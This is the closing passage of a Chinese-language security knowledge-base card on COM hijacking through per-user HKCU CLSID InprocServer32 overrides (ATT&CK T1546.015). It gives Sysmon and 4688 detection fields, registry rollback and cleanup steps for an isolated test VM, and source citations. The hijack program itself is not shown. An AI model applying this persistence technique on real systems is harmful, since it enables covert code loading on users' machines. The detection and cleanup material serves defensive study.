| Sysmon 7（Image loaded） | `Image`（客户端进程）、`ImageLoaded`（`<DLL_PATH>`）、`ProcessGuid`、`Hashes`、`Signed`、`Signature`、`SignatureStatus`、`OriginalFileName` | 以 Sysmon 1 的 `ProcessGuid` 锁定客户端进程，再关联同 `ProcessGuid` 的 7；`ImageLoaded` 落在自建目录且与基线哈希/签名不一致为关键特征。Sysmon 7 默认关闭且签名字段异步生成，可能为 `Unavailable`，须结合 `Get-AuthenticodeSignature` 与哈希补判；即使 `CoCreateInstance` 返回 `0x80040111`，只要 DLL 已加载仍会出现本事件 |
| HKCU CLSID 覆盖（主机侧只读核对） | `reg query "HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32"` 的 `(Default)` 与 `ThreadingModel`；与 `HKLM\SOFTWARE\Classes\CLSID\{<CLSID>}\InprocServer32` 对照；32 位视图另查 `/reg:32` | HKCU 默认值为非系统路径的自建 DLL、且同名 CLSID 在 HKLM 存在注册时，构成每用户覆盖；本卡退出后 HKCU 键应恢复到备份前状态。正常软件安装/更新也会写 HKCU CLSID，需结合路径可写性、签名与时间窗排除误报 |
| Sysmon 1 / Security 4688 | Sysmon 1：`Image`、`CommandLine`、`ParentImage`、`ProcessGuid`；4688：`New Process Name`、`Creator Process Name`、`Process Command Line` | 记录客户端进程启动及 `--clsid`/`--dll-path` 参数（命令行暴露 `<CLSID>` 与 `<DLL_PATH>`，仅为隔离测试可读）；4688 命令行需开启「Include command line in process creation events」否则为空 |
| ATT&CK 技术映射 | T1546.015（Component Object Model Hijacking，对应 HKCU `CLSID\InprocServer32` 覆盖与进程内加载）、T1574.001（DLL Search Order Hijacking 仅适用于其他侧加载路径，本卡不直接映射） | 库内检测映射文件尚未入库，规则与映射位置：写卡时回填；已有 `T1546.015` 标签的 Sysmon 规则见 [include_com_hijack.xml](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_com_hijack.xml)，配置库入口见 [模块化Sysmon检测配置-olafhartong/README.md](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/README.md) |

## 清理与回滚
本卡只改动 `HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32` 及其父键（且仅当原本不存在时删除父空键），不写 HKLM、服务、计划任务与系统安全策略：

1. 写入前导出完整键备份：`reg export "HKCU\Software\Classes\CLSID\{<CLSID>}" <备份.reg>`；导出文件放在隔离机非入库目录，测试结束随测试目录一并删除。
2. 程序正常退出或异常退出时由 `RegRollback` 自动执行：若本次新建 `InprocServer32` 键则 `RegDeleteTreeW` 删除该键；若原键存在则把默认值与 `ThreadingModel` 恢复为备份值或删除本卡新增值；若本次新建 CLSID 键则用 `RegDeleteKeyW` 只删空键，不强制删非空键。
3. 人工核对与补充清理（PowerShell 5.1/7.4+）：
   - `reg query "HKCU\Software\Classes\CLSID\{<CLSID>}\InprocServer32"` 应返回「找不到指定的键/值」，或与原备份逐值一致；
   - 若程序被强制终止而来不及回滚，按 `<备份.reg>` 用 `reg import <备份.reg>` 恢复，或对自建 CLSID 执行 `Remove-Item -Path 'HKCU:\Software\Classes\CLSID\{<CLSID>}\InprocServer32' -Recurse -Force` 后再删除空的 CLSID 子键；操作对象必须是本次自建或明确授权的 CLSID。
4. 删除隔离机自建目录中的 `<HOST_EXE>`、`cskf_com_hijack.cpp`、`cskf_com_proxy_skeleton.cpp`、`<DLL_PATH>`、`<备份.reg>`、`./cskf.json` 与由 `2>` 生成的 `<LOG_FILE>`；确认未向 System32、Windows 目录或第三方软件目录写入文件。
5. 复验：再次运行 `cskf_com_hijack.exe --selftest`（不写注册表），再按 [D07 第 5.2 节](宿主清单与触发点.md) 步骤 8 复查注册表与 Sysmon 12/13/7；确认恢复后客户端激活不再命中 `<DLL_PATH>`（应为 `0x80040154` 或原有注册实现）。若回滚不彻底或系统状态异常，恢复实验前虚拟机快照。

## 来源与许可
### 库内文件与官方文档
- [宿主清单与触发点（R-C2X-D07）](宿主清单与触发点.md)：宿主选择判据、示例 B-1 进程内 COM 服务器、COM 类别事件字段、失败分支与官方文档核对表；版本 R-C2X-D07，取得日期 2026-12-22，许可 MIT（项目补写）。
- [公共约定（R-C2X-D02）](../../../../../项目文档/代码卡组装/公共约定.md)：占位符四层注入、JSON Lines 字段、退出码 0–4 与依赖基线；版本 R-C2X-D02，取得日期 2026-12-22，许可 MIT（项目补写）。
- [数据契约](../../../../../项目文档/数据契约.md)「代码卡」节、[写作规范](../../../../../项目文档/写作规范.md)：卡头、代码单元、收尾四节与注释要求；取得日期 2026-12-22，许可 MIT（项目补写）。
- [Windows 端点攻防代码卡 README](../README.md) `白加黑/` 节：R-C2X-46 规划路径与依赖 D07；取得日期 2026-12-22，许可 MIT（项目补写）。
- [模块化Sysmon检测配置-olafhartong/README.md](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/README.md)：上游 [olafhartong/sysmon-modular](https://github.com/olafhartong/sysmon-modular)，固定提交 `a45dedb13a43c0d8ea1fc6b580a0ac396fa74457`（2026-10-14），取得日期 2026-12-20，许可 MIT；其中 [include_com_hijack.xml](../../../../检测响应/Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/12_13_14_registry_event/include_com_hijack.xml) 含 `technique_id=T1546.015` 标签。
- Microsoft Learn 官方文档（经 [D07 第 6 节](宿主清单与触发点.md) 于 2026-12-22 核对，取得日期 2026-12-22，许可与条款以对应 URL 为准）：`https://learn.microsoft.com/en-us/windows/win32/com/inprocserver32`、`https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon`、`https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events`、`https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-best-practices`。`RegCreateKeyExW`、`RegSetValueExW`、`RegDeleteTreeW`、`CoCreateInstance`、`DllGetClassObject` 的函数签名与 HRESULT 数值按 Windows SDK 10.0.22621 头文件核对，未在本次离线核对中逐页联网复查（版本：写卡时回填）。

### 本卡出处

来源：《COM 劫持加载（R-C2X-46）》（发布者：CyberSecurityKnowledgeFramework 项目），原始地址：库内 `知识库/Windows/Windows端点攻防/代码卡/白加黑/COM劫持.md`；版本：R-C2X-46 首次撰写，无上游版本；取得日期：2026-12-22；许可：MIT（项目补写）。文中 C++17 源码、JSON 示例与说明文字为项目原创补写，Microsoft 产品名称、事件编号、注册表路径、API 名与 URL 归 Microsoft 所有，仅作出处标注与事实核对。
